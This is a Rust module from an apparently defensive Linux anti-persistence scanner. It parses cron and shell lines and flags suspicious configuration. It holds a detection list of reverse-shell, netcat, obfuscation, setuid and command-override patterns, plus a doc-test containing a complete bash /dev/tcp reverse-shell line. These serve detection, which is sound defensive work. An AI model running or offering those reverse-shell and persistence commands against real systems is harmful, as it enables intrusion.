//! Shared helpers for reading configuration and flagging dangerous content.
//!
//! The anti-persistence checks mostly follow the same shape: read some config,
//! decide which parts are suspicious, show the operator, offer to act. The
//! detection half lives here so it can be tested without touching the system.

use std::fs;
use std::path::{Path, PathBuf};

use walkdir::WalkDir;

/// Substrings that are rarely legitimate inside a config file, startup script,
/// or scheduled job, paired with why they matter.
///
/// Deliberately specific: a check that flags every `curl` in every dotfile
/// wastes an operator's time during a competition. These are patterns that
/// indicate fetch-and-execute, reverse shells, obfuscation, or privilege
/// retention rather than ordinary administration.
pub const SUSPICIOUS_PATTERNS: &[(&str, &str)] = &[
    ("/dev/tcp/", "bash network redirection (reverse shell)"),
    ("/dev/udp/", "bash network redirection (reverse shell)"),
    ("bash -i", "spawns an interactive shell"),
    ("sh -i", "spawns an interactive shell"),
    ("nc -e", "netcat command execution"),
    ("ncat -e", "netcat command execution"),
    ("netcat -e", "netcat command execution"),
    ("mkfifo", "named pipe, common in reverse shells"),
    ("base64 -d", "base64 decoding (obfuscation)"),
    ("base64 --decode", "base64 decoding (obfuscation)"),
    ("| sh", "pipes output into a shell"),
    ("|sh", "pipes output into a shell"),
    ("| bash", "pipes output into a shell"),
    ("|bash", "pipes output into a shell"),
    ("python -c", "inline interpreter payload"),
    ("python3 -c", "inline interpreter payload"),
    ("perl -e", "inline interpreter payload"),
    ("ruby -e", "inline interpreter payload"),
    ("php -r", "inline interpreter payload"),
    ("chmod +s", "sets the setuid bit"),
    ("chmod u+s", "sets the setuid bit"),
    ("chmod 4755", "sets the setuid bit"),
    ("chattr +i", "makes a file immutable"),
    ("chmod 777", "world-writable permission (dropper staging)"),
    ("setsid", "detaches from the controlling terminal"),
    ("curl", "fetches remote content"),
    ("wget", "fetches remote content"),
    (
        "crontab -",
        "writes crontab from stdin (persistence bootstrapping)",
    ),
    (
        "at now",
        "schedules a one-shot job immediately (at job persistence)",
    ),
    ("| at ", "pipes command into at scheduler"),
    ("|at ", "pipes command into at scheduler"),
    (
        "systemctl enable",
        "enables a service at boot (persistence installation)",
    ),
    // Shell-poison function overrides -- any bash function that shadows a security-critical
    // command blocks defenders from using it during an incident.
    ("passwd ()", "bash function overrides security command"),
    ("passwd()", "bash function overrides security command"),
    ("chpasswd ()", "bash function overrides security command"),
    ("chpasswd()", "bash function overrides security command"),
    ("chattr ()", "bash function overrides security command"),
    ("chattr()", "bash function overrides security command"),
    ("userdel ()", "bash function overrides security command"),
    ("userdel()", "bash function overrides security command"),
    ("systemctl ()", "bash function overrides security command"),
    ("systemctl()", "bash function overrides security command"),
    ("rm ()", "bash function overrides security command"),
    ("rm()", "bash function overrides security command"),
    ("chmod ()", "bash function overrides security command"),
    ("chmod()", "bash function overrides security command"),
    ("kill ()", "bash function overrides security command"),
    ("kill()", "bash function overrides security command"),
    ("iptables ()", "bash function overrides security command"),
    ("iptables()", "bash function overrides security command"),
    ("adduser ()", "bash function overrides security command"),
    ("adduser()", "bash function overrides security command"),
];

/// Directories that no legitimate system config should execute out of.
pub const UNTRUSTED_EXEC_DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/home/"];

/// Distinct reasons `text` looks suspicious. Empty means nothing matched.
///
/// Reasons are deduplicated, so three different `chmod` spellings that all
/// mean "sets the setuid bit" report that once.
///
/// # Examples
///
/// ```
/// use linux_defender::core::scan::suspicious_matches;
///
/// // Ordinary configuration raises nothing.
/// assert!(suspicious_matches("export PATH=$PATH:/usr/local/bin").is_empty());
///
/// // A reverse shell is explained, not merely flagged.
/// let reasons = suspicious_matches("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
/// assert!(reasons.contains(&"bash network redirection (reverse shell)"));
/// assert!(reasons.contains(&"spawns an interactive shell"));
/// ```
pub fn suspicious_matches(text: &str) -> Vec<&'static str> {
    let lowered = text.to_lowercase();
    let mut reasons: Vec<&'static str> = SUSPICIOUS_PATTERNS
        .iter()
        .filter(|(needle, _)| contains_token(&lowered, needle))
        .map(|(_, why)| *why)
        .collect();

    reasons.sort_unstable();
    reasons.dedup();
    reasons
}

/// Characters that continue a word for boundary purposes.
fn is_word_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.')
}

/// True when `needle` occurs in `hay` as a whole token rather than inside a
/// longer word.
///
/// A needle that starts with a word character must not be preceded by one,
/// and a needle that ends with a word character must not be followed by one.
/// So `nc -e` does not match `rsync -e ssh`, `sh -i` does not match
/// `ssh -i key`, `| sh` does not match `| sha256sum`, `rm()` does not match
/// `confirm()`, and `crontab -` does not match `crontab -l`.
///
/// # Examples
///
/// ```
/// use linux_defender::core::scan::contains_token;
///
/// assert!(contains_token("x | sh", "| sh"));
/// assert!(!contains_token("x | sha256sum", "| sh"));
/// assert!(!contains_token("rsync -e ssh a b", "nc -e"));
/// ```
pub fn contains_token(hay: &str, needle: &str) -> bool {
    let Some(first) = needle.chars().next() else {
        return false;
    };
    let last = needle.chars().last().unwrap_or(first);
    let check_before = is_word_char(first);
    let check_after = is_word_char(last);
    hay.match_indices(needle).any(|(idx, _)| {
        let before_ok = !check_before || !hay[..idx].chars().next_back().is_some_and(is_word_char);
        let after_ok = !check_after
            || !hay[idx + needle.len()..]
                .chars()
                .next()
                .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
        before_ok && after_ok
    })
}

/// Tokens of a shell command line with redirections removed.
///
/// `> /tmp/log`, `2>/tmp/err`, `>>out`, `< in` and `&>x` are dropped together
/// with their targets, since writing a log under `/tmp` is not executing
/// anything from there.
pub fn tokens_without_redirects(text: &str) -> Vec<&str> {
    split_redirects(text).0
}

/// Split a command into its tokens and the files redirected into it with
/// `<` (`< /tmp/x`, `0</tmp/x`). Output redirections, here-documents
/// (`<<EOF`, `<<<`) and descriptor duplication (`<&3`) are dropped together
/// with their targets.
fn split_redirects(text: &str) -> (Vec<&str>, Vec<&str>) {
    let mut toks = Vec::new();
    let mut inputs = Vec::new();
    // Some(is_input) when the previous token was a bare operator.
    let mut pending: Option<bool> = None;
    for tok in text.split_whitespace() {
        if let Some(is_input) = pending.take() {
            if is_input && !tok.starts_with('&') {
                inputs.push(tok);
            }
            continue;
        }
        let stripped = tok.trim_start_matches(|c: char| c.is_ascii_digit() || c == '&');
        if stripped.starts_with('>') || stripped.starts_with('<') {
            let is_input = stripped.starts_with('<')
                && !stripped.starts_with("<<")
                && !stripped[1..].starts_with('&');
            let target = stripped.trim_start_matches(['>', '<', '&', '|']);
            if target.is_empty() {
                pending = Some(is_input);
            } else if is_input {
                inputs.push(target);
            }
            continue;
        }
        toks.push(tok);
    }
    (toks, inputs)
}

/// A program that runs another command given on its own command line.
struct Wrapper {
    /// Base name of the program.
    name: &'static str,
    /// Options that take a separate value (`sudo -u root`, `nice -n 19`).
    value_opts: &'static [&'static str],
    /// Positional arguments before the wrapped command (`timeout 10 cmd`).
    positionals: usize,
    /// Options whose value is a whole command line (`su -c '...'`).
    command_opts: &'static [&'static str],
    /// Runs nothing unless a command option is given (`su user` alone is a
    /// login shell, not a command).
    needs_command_opt: bool,
}

/// Wrappers skipped to reach the command they run.
const WRAPPERS: &[Wrapper] = &[
    Wrapper {
        name: "sudo",
        value_opts: &["-u", "-g", "-h", "-p", "-C", "-D", "-r", "-t", "-U", "-T"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "doas",
        value_opts: &["-u", "-C"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "su",
        value_opts: &["-s", "--shell", "-g", "-G", "-w"],
        positionals: 1,
        command_opts: &["-c", "--command"],
        needs_command_opt: true,
    },
    Wrapper {
        name: "runuser",
        value_opts: &["-u", "--user", "-g", "--group", "-G", "-s", "--shell", "-w"],
        positionals: 0,
        command_opts: &["-c", "--command"],
        needs_command_opt: false,
    },
    Wrapper {
        name: "env",
        value_opts: &["-u", "--unset", "-C", "--chdir"],
        positionals: 0,
        command_opts: &["-S", "--split-string"],
        needs_command_opt: false,
    },
    Wrapper {
        name: "nice",
        value_opts: &["-n", "--adjustment"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "ionice",
        value_opts: &["-c", "--class", "-n", "--classdata"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "timeout",
        value_opts: &["-s", "--signal", "-k", "--kill-after"],
        positionals: 1,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "flock",
        value_opts: &["-w", "--timeout", "-E", "--conflict-exit-code"],
        positionals: 1,
        command_opts: &["-c", "--command"],
        needs_command_opt: false,
    },
    Wrapper {
        name: "stdbuf",
        value_opts: &["-i", "-o", "-e"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "chrt",
        value_opts: &[],
        positionals: 1,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "taskset",
        value_opts: &[],
        positionals: 1,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "xargs",
        value_opts: &["-I", "-n", "-P", "-d", "-E", "-L", "-s", "-a"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "time",
        value_opts: &["-f", "--format", "-o", "--output"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "exec",
        value_opts: &["-a"],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "nohup",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "setsid",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "command",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "builtin",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    Wrapper {
        name: "unbuffer",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
    // `busybox sh /tmp/x`: the applet name is the command.
    Wrapper {
        name: "busybox",
        value_opts: &[],
        positionals: 0,
        command_opts: &[],
        needs_command_opt: false,
    },
];

/// How an interpreter's arguments say what file it runs.
struct Interpreter {
    /// Base names, matched with an optional version suffix (`python3.11`).
    names: &'static [&'static str],
    /// A shell: `-c` (alone or in a cluster such as `-lc`) starts a command
    /// line, which is parsed like any other.
    shell: bool,
    /// Options followed by inline code or a module name: no file runs.
    inline_opts: &'static [&'static str],
    /// Options that take a separate value that is not executed.
    value_opts: &'static [&'static str],
    /// Options whose value is a file that runs (`awk -f`, `java -jar`).
    script_opts: &'static [&'static str],
    /// Whether the first positional argument is the script (not for `awk`,
    /// whose first positional is program text, or `java`, a class name).
    positional_script: bool,
}

/// Interpreters whose script argument is judged as executed.
const INTERPRETERS: &[Interpreter] = &[
    Interpreter {
        names: &[
            "sh", "bash", "dash", "zsh", "ksh", "mksh", "ash", "yash", "fish",
        ],
        shell: true,
        inline_opts: &[],
        value_opts: &["-o", "+o", "-O", "+O"],
        script_opts: &["--rcfile", "--init-file"],
        positional_script: true,
    },
    Interpreter {
        names: &["python"],
        shell: false,
        inline_opts: &["-c", "-m"],
        value_opts: &["-W", "-X", "-Q"],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["perl"],
        shell: false,
        inline_opts: &["-e", "-E"],
        value_opts: &["-I"],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["ruby"],
        shell: false,
        inline_opts: &["-e"],
        value_opts: &["-I", "-r", "-C", "-E"],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["php"],
        shell: false,
        inline_opts: &["-r"],
        value_opts: &["-d", "-c", "-z"],
        script_opts: &["-f"],
        positional_script: true,
    },
    Interpreter {
        names: &["node", "nodejs"],
        shell: false,
        inline_opts: &["-e", "--eval", "-p", "--print"],
        value_opts: &["-r", "--require", "--import"],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["lua", "luajit"],
        shell: false,
        inline_opts: &["-e"],
        value_opts: &["-l"],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["tclsh", "wish"],
        shell: false,
        inline_opts: &[],
        value_opts: &[],
        script_opts: &[],
        positional_script: true,
    },
    Interpreter {
        names: &["awk", "gawk", "mawk", "nawk"],
        shell: false,
        inline_opts: &[],
        value_opts: &["-F", "-v"],
        script_opts: &["-f"],
        positional_script: false,
    },
    Interpreter {
        names: &["java"],
        shell: false,
        inline_opts: &[],
        value_opts: &[],
        script_opts: &["-jar", "-cp", "-classpath", "--class-path"],
        positional_script: false,
    },
];

/// `base` is `name` or `name` followed by a version (`python3`, `php8.2`).
fn versioned_name(base: &str, name: &str) -> bool {
    base.strip_prefix(name)
        .is_some_and(|rest| rest.chars().all(|c| c.is_ascii_digit() || c == '.'))
}

/// The interpreter `base` names, if any.
fn interpreter(base: &str) -> Option<&'static Interpreter> {
    INTERPRETERS
        .iter()
        .find(|i| i.names.iter().any(|n| versioned_name(base, n)))
}

/// A shell option cluster that includes `-c` (`-c`, `-lc`, `-ec`).
fn is_shell_command_flag(tok: &str) -> bool {
    tok == "--command"
        || tok.strip_prefix('-').is_some_and(|f| {
            !f.is_empty()
                && !f.starts_with('-')
                && f.chars().all(|c| c.is_ascii_alphabetic())
                && f.contains('c')
        })
}

/// Last path component of a command word.
fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

/// Deepest nesting of `-c` command lines followed (`sh -c "sh -c '...'"`).
const MAX_COMMAND_DEPTH: usize = 8;

/// Push what the command in `toks` executes: its program, the script an
/// interpreter runs, the files fed to an interpreter on stdin, and, through
/// wrappers and `-c`, the command they run in turn.
fn collect_executed<'a>(
    toks: &[&'a str],
    inputs: &[&'a str],
    is_user: &dyn Fn(&str) -> bool,
    depth: usize,
    out: &mut Vec<&'a str>,
) {
    if depth > MAX_COMMAND_DEPTH {
        return;
    }
    let no_user = |_: &str| false;
    let is_schedule = |t: &str| {
        t.starts_with('@')
            || (!t.is_empty()
                && t.chars()
                    .all(|c| c.is_ascii_digit() || matches!(c, '*' | '/' | ',' | '-')))
    };
    let is_assignment = |t: &str| {
        t.split_once('=').is_some_and(|(k, _)| {
            !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        })
    };

    let mut i = 0;
    while i < toks.len() && (is_schedule(toks[i]) || is_assignment(toks[i])) {
        i += 1;
    }
    // `/etc/crontab` and `/etc/cron.d` lines carry a user before the command.
    if i + 1 < toks.len() && is_user(toks[i]) {
        i += 1;
    }

    // Wrappers, each possibly with options, positionals or a command option.
    loop {
        while i < toks.len() && is_assignment(toks[i]) {
            i += 1;
        }
        let Some(wrapper) = toks
            .get(i)
            .and_then(|t| WRAPPERS.iter().find(|w| w.name == base_name(t)))
        else {
            break;
        };
        i += 1;
        // Options may come before or after the positionals (`su user -c x`,
        // `flock file -c x`); the first other word after them is the command.
        // A lone `-` is an option too (`su -`, `env -`).
        let mut positionals_left = wrapper.positionals;
        while let Some(&tok) = toks.get(i) {
            if tok.starts_with('-') {
                i += 1;
                if tok == "--" {
                    i = (i + positionals_left).min(toks.len());
                    break;
                }
                if wrapper.command_opts.contains(&tok) {
                    collect_executed(&toks[i..], &[], &no_user, depth + 1, out);
                    return;
                }
                if wrapper.value_opts.contains(&tok) {
                    i += 1;
                }
                continue;
            }
            if positionals_left == 0 {
                break;
            }
            positionals_left -= 1;
            i += 1;
        }
        if wrapper.needs_command_opt {
            return;
        }
    }

    let Some(&program) = toks.get(i) else {
        return;
    };
    out.push(program);
    let base = base_name(program);

    if base == "source" || base == "." {
        out.extend(toks.get(i + 1));
        return;
    }
    let Some(interp) = interpreter(base) else {
        return;
    };

    let mut j = i + 1;
    while j < toks.len() {
        let tok = toks[j];
        if tok == "--" {
            if interp.positional_script {
                out.extend(toks.get(j + 1));
            }
            break;
        }
        if let Some((opt, value)) = tok.split_once('=')
            && opt.starts_with("--")
        {
            if interp.script_opts.contains(&opt) {
                out.push(value);
            }
            j += 1;
            continue;
        }
        if tok.len() > 1 && (tok.starts_with('-') || (interp.shell && tok.starts_with('+'))) {
            if interp.shell && is_shell_command_flag(tok) {
                collect_executed(&toks[j + 1..], &[], &no_user, depth + 1, out);
                return;
            }
            if interp.inline_opts.contains(&tok) {
                break;
            }
            if interp.script_opts.contains(&tok) {
                out.extend(toks.get(j + 1));
                j += 2;
                continue;
            }
            j += if interp.value_opts.contains(&tok) {
                2
            } else {
                1
            };
            continue;
        }
        if interp.positional_script {
            out.push(tok);
        }
        break;
    }
    // `bash < /tmp/x` runs the file it reads.
    out.extend_from_slice(inputs);
}

/// The words a cron or shell line actually executes.
///
/// The line is split into commands on `;`, `|`, `&`, `(`, `)` and backticks.
/// In each command, cron schedule fields (`*/5`, `0`, `@reboot`) and
/// environment assignments are skipped. When the next token is an account
/// name (`is_user`, for `/etc/crontab` and `/etc/cron.d` lines that carry a
/// user field) the token after it is the command instead.
///
/// Wrappers (`sudo -u x`, `nice -n 19`, `timeout 10`, `/usr/bin/env`, ...)
/// are skipped with their options, and `su -c`/`flock -c`/`env -S` command
/// lines are followed. Besides the program itself, an interpreter's script
/// (`bash /tmp/x`, `python3 /dev/shm/y.py`, `java -jar /tmp/a.jar`), the
/// command line of a shell's `-c`, the file of `source`/`.`, and files fed
/// to an interpreter with `<` count as executed. Other arguments, inline
/// code (`python -c`, `perl -e`) and output redirections do not.
pub fn command_words<'a>(line: &'a str, is_user: &dyn Fn(&str) -> bool) -> Vec<&'a str> {
    let unquote = |t: &'a str| t.trim_matches(|c| c == '\'' || c == '"');
    let mut words = Vec::new();
    for segment in line.split([';', '|', '&', '(', ')', '`']) {
        let (toks, inputs) = split_redirects(segment);
        let toks: Vec<&str> = toks
            .into_iter()
            .map(unquote)
            .filter(|t| !t.is_empty())
            .collect();
        let inputs: Vec<&str> = inputs.into_iter().map(unquote).collect();
        collect_executed(&toks, &inputs, is_user, 0, &mut words);
    }
    words
}

/// True when `path` is under one of [`VOLATILE_EXEC_DIRS`].
fn in_volatile_dir(path: &str) -> bool {
    VOLATILE_EXEC_DIRS.iter().any(|d| path.starts_with(d))
}

/// True when a word `line` executes lives under a volatile directory.
pub fn executes_from_volatile_dir(line: &str, is_user: &dyn Fn(&str) -> bool) -> bool {
    command_words(line, is_user)
        .iter()
        .any(|w| in_volatile_dir(w))
}

/// True when `line` mentions a volatile directory outside a redirection, for
/// example as an argument (`wget -O /tmp/x`). Weaker than
/// [`executes_from_volatile_dir`].
pub fn mentions_volatile_dir(line: &str) -> bool {
    tokens_without_redirects(line)
        .iter()
        .any(|t| VOLATILE_EXEC_DIRS.iter().any(|d| t.contains(d)))
}

/// True when a word `line` executes is a hidden file (`/usr/lib/.helper`).
/// Option values (`--defaults-file=/root/.my.cnf`) and arguments are ignored.
pub fn executes_hidden_path(line: &str, is_user: &dyn Fn(&str) -> bool) -> bool {
    command_words(line, is_user).iter().any(|w| {
        w.contains('/')
            && w.rsplit('/')
                .next()
                .is_some_and(|b| b.starts_with('.') && b != "." && b != "..")
    })
}

/// Account-name predicate backed by `/etc/passwd`, read once per call site.
pub fn passwd_user_predicate() -> impl Fn(&str) -> bool {
    let users: std::collections::HashSet<String> = crate::core::collect_users()
        .unwrap_or_default()
        .into_iter()
        .collect();
    move |name: &str| users.contains(name)
}

/// Reasons that are common in legitimate config and so are never, on their
/// own, enough to auto-remove anything. A stock certbot cron runs `perl -e`,
/// health checks `curl`, backup jobs live in `/home`. A hit made only of these
/// is reported for review; removal needs at least one reason not listed here.
pub const WEAK_REASONS: &[&str] = &[
    "base64 decoding (obfuscation)",
    "inline interpreter payload",
    "makes a file immutable",
    "world-writable permission (dropper staging)",
    "detaches from the controlling terminal",
    "fetches remote content",
    "schedules a one-shot job immediately (at job persistence)",
    "pipes command into at scheduler",
    "enables a service at boot (persistence installation)",
    // module-specific extras
    "nohup background",
    "chmod +x",
    "background execution detached from terminal",
    "make-executable (stage two of a dropper)",
    "execution from a home directory",
    "references untrusted directory (argument)",
    "references a hidden path (argument)",
];

/// True when `reason` is strong enough to justify automatic removal.
pub fn is_strong_reason(reason: &str) -> bool {
    !WEAK_REASONS.contains(&reason)
}

/// True when any of `reasons` is strong (see [`WEAK_REASONS`]).
pub fn has_strong_reason<S: AsRef<str>>(reasons: &[S]) -> bool {
    reasons.iter().any(|r| is_strong_reason(r.as_ref()))
}

/// Volatile, world-writable directories nothing legitimate executes from.
pub const VOLATILE_EXEC_DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

/// True when `text` references a [`VOLATILE_EXEC_DIRS`] path.
pub fn references_volatile_dir(text: &str) -> bool {
    VOLATILE_EXEC_DIRS.iter().any(|dir| text.contains(dir))
}

/// True when `text` runs netcat (`nc`, `ncat`, `netcat`) as a command, as
/// opposed to merely containing the letters "nc -" (`rsync -a`, `sync -f`).
pub fn invokes_netcat(text: &str) -> bool {
    text.split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')' | '`'))
        .map(|tok| tok.trim_matches(|c| c == '\'' || c == '"'))
        .map(|tok| tok.rsplit('/').next().unwrap_or(tok))
        .any(|cmd| {
            matches!(
                cmd,
                "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd"
            )
        })
}

/// Whether `text` references an executable under a world-writable directory.
///
/// # Examples
///
/// ```
/// use linux_defender::core::scan::references_untrusted_dir;
///
/// assert!(references_untrusted_dir(r#"RUN+="/tmp/payload""#));
/// assert!(!references_untrusted_dir(r#"RUN+="/usr/bin/logger""#));
/// ```
pub fn references_untrusted_dir(text: &str) -> bool {
    UNTRUSTED_EXEC_DIRS.iter().any(|dir| text.contains(dir))
}

/// Trim surrounding whitespace, returning `None` for lines that carry no
/// directive at all — blanks and whole-line `#` or `;` comments.
///
/// # Examples
///
/// ```
/// use linux_defender::core::scan::effective_line;
///
/// assert_eq!(effective_line("  exit 0  "), Some("exit 0"));
/// assert_eq!(effective_line("# installed by the admin"), None);
/// assert_eq!(effective_line("   "), None);
/// ```
pub fn effective_line(line: &str) -> Option<&str> {
    let trimmed = line.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
        return None;
    }
    Some(trimmed)
}

/// Read every regular file under `dir` as UTF-8 text, sorted by path.
///
/// A missing directory yields an empty list; unreadable and non-UTF-8 files
/// are skipped rather than failing the whole check.
pub fn read_text_files(dir: &Path) -> Vec<(PathBuf, String)> {
    let mut files: Vec<(PathBuf, String)> = WalkDir::new(dir)
        .into_iter()
        .filter_map(|e| e.ok())
        .filter(|e| e.path().is_file())
        .filter_map(|e| read_text_file(e.path()).map(|contents| (e.path().to_path_buf(), contents)))
        .collect();

    files.sort_by(|a, b| a.0.cmp(&b.0));
    files
}

/// Largest prefix of a file the scanners will read. Config files are tiny; an
/// attacker-planted multi-gigabyte file must not exhaust memory.
pub const MAX_SCAN_READ: u64 = 16 * 1024 * 1024;

/// Open `path` without blocking and return it with its metadata.
///
/// `O_NONBLOCK` matters for FIFOs: a plain `open` on a named pipe blocks until
/// a writer appears, which an attacker can arrange never to happen, hanging
/// the scan forever. Symlinks are followed, as config paths often are links.
pub fn open_nonblocking(path: &Path) -> std::io::Result<(fs::File, fs::Metadata)> {
    use std::os::unix::fs::OpenOptionsExt;
    let file = fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NONBLOCK)
        .open(path)?;
    let meta = file.metadata()?;
    Ok((file, meta))
}

/// Read at most `max` bytes of `path`, refusing anything but a regular file
/// (FIFOs, sockets, devices and directories are errors).
pub fn read_regular_file(path: &Path, max: u64) -> std::io::Result<Vec<u8>> {
    use std::io::Read;
    let (file, meta) = open_nonblocking(path)?;
    if !meta.file_type().is_file() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("{} is not a regular file", path.display()),
        ));
    }
    let mut buf = Vec::with_capacity(meta.len().min(max) as usize);
    file.take(max).read_to_end(&mut buf)?;
    Ok(buf)
}

/// Shell startup files where an exported variable would take effect for
/// every session: system-wide files, `/etc/profile.d`, `/etc/environment`,
/// `/etc/skel`, and the dotfiles of every account that can log in.
pub fn shell_startup_files() -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = [
        "/etc/environment",
        "/etc/profile",
        "/etc/bash.bashrc",
        "/etc/bashrc",
        "/etc/zsh/zshrc",
        "/etc/zshrc",
        "/etc/zsh/zshenv",
    ]
    .iter()
    .map(PathBuf::from)
    .collect();
    for dir in ["/etc/profile.d", "/etc/skel"] {
        if let Ok(entries) = fs::read_dir(dir) {
            files.extend(entries.flatten().map(|e| e.path()));
        }
    }
    if let Ok(accounts) = crate::core::collect_accounts() {
        for account in accounts.iter().filter(|a| a.can_log_in()) {
            for name in [
                ".bashrc",
                ".bash_profile",
                ".bash_login",
                ".profile",
                ".zshrc",
                ".zshenv",
                ".pam_environment",
            ] {
                files.push(account.home.join(name));
            }
        }
    }
    files
}

/// Lines in `text` that assign `var` (`VAR=`, `VAR+=`, `export VAR=`,
/// `declare -x VAR=`, or `VAR DEFAULT=` in pam_environment).
pub fn variable_assignments(text: &str, var: &str) -> Vec<String> {
    text.lines()
        .filter_map(effective_line)
        .filter(|line| {
            line.split(|c: char| c.is_whitespace() || c == ';')
                .any(|tok| {
                    tok.strip_prefix(var)
                        .is_some_and(|rest| rest.starts_with('=') || rest.starts_with("+="))
                })
                || line.split_whitespace().next() == Some(var) && line.contains("DEFAULT=")
        })
        .map(str::to_string)
        .collect()
}

/// Non-empty values of `var` in the environment of running processes, as
/// `(pid, command name, value)`. This sees what users' shells actually run
/// with, which the defender's own (sudo-scrubbed) environment never does.
pub fn process_env_values(var: &str) -> Vec<(u32, String, String)> {
    let prefix = format!("{var}=");
    let me = std::process::id();
    let Ok(entries) = fs::read_dir("/proc") else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for entry in entries.flatten() {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|n| n.parse::<u32>().ok())
        else {
            continue;
        };
        if pid == me {
            continue;
        }
        let Ok(environ) = fs::read(entry.path().join("environ")) else {
            continue;
        };
        for kv in environ.split(|b| *b == 0) {
            let kv = String::from_utf8_lossy(kv);
            if let Some(value) = kv.strip_prefix(&prefix)
                && !value.trim().is_empty()
            {
                let comm = fs::read_to_string(entry.path().join("comm"))
                    .map(|c| c.trim().to_string())
                    .unwrap_or_default();
                out.push((pid, comm, value.to_string()));
            }
        }
    }
    out
}

/// Report where `var` is set: startup files that assign it and running
/// processes that carry it. `module` names the findings; `why` explains the
/// risk. Returns the number of findings emitted.
pub fn report_variable(
    ctx: &crate::core::DefenderContext,
    module: &'static str,
    var: &str,
    why: &str,
) -> usize {
    use crate::core::{Action, Finding, Severity, Verdict};
    let mut count = 0;

    for file in shell_startup_files() {
        let Some(text) = read_text_file(&file) else {
            continue;
        };
        for line in variable_assignments(&text, var) {
            let reasons = suspicious_matches(&line);
            let severity = if reasons.is_empty() {
                Severity::Medium
            } else {
                Severity::High
            };
            ctx.emit(
                Finding::new(
                    severity,
                    module,
                    format!("{var} set in {}: {}", file.display(), line),
                    format!(
                        "file: {}\nline: {}\npatterns: {}",
                        file.display(),
                        line,
                        reasons.join(", ")
                    ),
                )
                .with_path(file.clone())
                .with_verdict(Verdict::Investigate, why.to_string())
                .with_action(Action::Manual(format!(
                    "remove the {var} line from {}",
                    file.display()
                ))),
            );
            count += 1;
        }
    }

    // Group running processes by value so one hijacked login does not flood
    // the findings list.
    let mut by_value: std::collections::BTreeMap<String, Vec<String>> = Default::default();
    for (pid, comm, value) in process_env_values(var) {
        by_value
            .entry(value)
            .or_default()
            .push(format!("{pid} ({comm})"));
    }
    for (value, procs) in by_value {
        ctx.emit(
            Finding::new(
                Severity::High,
                module,
                format!(
                    "{var} is set in {} running process(es): {}",
                    procs.len(),
                    value
                ),
                format!("value: {}\nprocesses: {}", value, procs.join(", ")),
            )
            .with_verdict(
                Verdict::Investigate,
                format!(
                    "{why} Find where it is exported, remove it, and restart the \
                     affected sessions or services."
                ),
            )
            .with_action(Action::Manual(format!("grep -r {var} /etc /home /root"))),
        );
        count += 1;
    }

    count
}

/// Read up to [`MAX_SCAN_READ`] bytes of `path` as text, replacing invalid
/// UTF-8 instead of giving up.
///
/// Use this for anything an attacker can write. One latin-1 byte in a
/// webshell banner or an authorized_keys comment must not make the scanner
/// skip the file while PHP or sshd happily read it.
pub fn read_text_lossy(path: &Path) -> Option<String> {
    read_regular_file(path, MAX_SCAN_READ)
        .ok()
        .map(|b| String::from_utf8_lossy(&b).into_owned())
}

/// Read the last `max` bytes of a log file as lossy text, starting at a line
/// boundary. Logs grow without limit and attackers can inject any byte into
/// them (user names, URLs), so a full strict-UTF-8 read is both slow and
/// easy to blind.
pub fn read_log_tail(path: &Path, max: u64) -> std::io::Result<String> {
    use std::io::{Read, Seek, SeekFrom};
    let (mut file, meta) = open_nonblocking(path)?;
    if !meta.file_type().is_file() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("{} is not a regular file", path.display()),
        ));
    }
    let start = meta.len().saturating_sub(max);
    file.seek(SeekFrom::Start(start))?;
    let mut buf = Vec::new();
    file.take(max).read_to_end(&mut buf)?;
    let mut text = String::from_utf8_lossy(&buf).into_owned();
    if start > 0
        && let Some(nl) = text.find('\n')
    {
        text.drain(..=nl);
    }
    Ok(text)
}

/// Read a single file as text, treating "missing" and "unreadable" alike.
pub fn read_text_file(path: &Path) -> Option<String> {
